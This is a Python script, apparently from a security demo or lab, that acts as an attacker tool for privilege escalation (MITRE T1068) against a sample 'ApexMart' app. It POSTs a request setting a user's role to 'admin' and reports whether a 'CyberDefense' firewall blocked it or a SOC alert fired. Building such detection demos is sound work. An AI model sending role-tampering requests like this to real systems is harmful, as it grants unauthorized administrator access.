#!/usr/bin/env python3
"""
Attacker Tool 3: Privilege Escalation Exploit
============================================
Simulates MITRE ATT&CK T1068: Exploitation for Privilege Escalation.
Exploits unauthorized role parameter tampering to elevate privileges to Administrator / Root.
"""

import argparse
import requests


def main():
    parser = argparse.ArgumentParser(description="Attacker Privilege Escalation Tool (T1068)")
    parser.add_argument("--target", default="http://localhost:5000", help="Target ApexMart URL (e.g. http://192.168.1.50:5000)")
    parser.add_argument("--user", default="john_doe", help="Username to elevate to admin (default: john_doe)")
    args = parser.parse_args()

    target = args.target.rstrip("/")
    priv_url = f"{target}/api/user/role"

    print("\n" + "=" * 65)
    print(" 🦹 ATTACKER TOOLKIT // 3. PRIVILEGE ESCALATION")
    print(f" Target Endpoint: {priv_url}")
    print(f" Target User:     {args.user}")
    print(" MITRE ATT&CK:    T1068 (Exploitation for Privilege Escalation)")
    print("=" * 65 + "\n")

    payload = {
        "username": args.user,
        "role": "admin",
    }

    try:
        resp = requests.post(
            priv_url,
            json=payload,
            headers={"Accept": "application/json"},
            timeout=5,
        )

        if resp.status_code == 403:
            print("\n [🚫] ATTACK HALTED -- HTTP 403 FORBIDDEN")
            print("      Our IP address was QUARANTINED by CyberDefense Active Firewall!")
            return

        if resp.status_code == 200:
            data = resp.json()
            print(f" [+] Status Code: HTTP 200 OK")
            print(f" [+] Server Response: {data.get('message', 'Privilege elevated')}")
            print(f" [★] User '{args.user}' has been granted 'admin' rights!")
            print("\n" + "=" * 65)
            print(" [✓] Check CyberDefense SOC Dashboard:")
            print("     A Tier 1 Privilege Escalation Alert (T1068) should now be active!")
            print("=" * 65 + "\n")
        else:
            print(f" [!] Privilege elevation failed with status HTTP {resp.status_code}: {resp.text}")

    except requests.exceptions.RequestException as e:
        print(f" [!] Request failed: {e}")


if __name__ == "__main__":
    main()

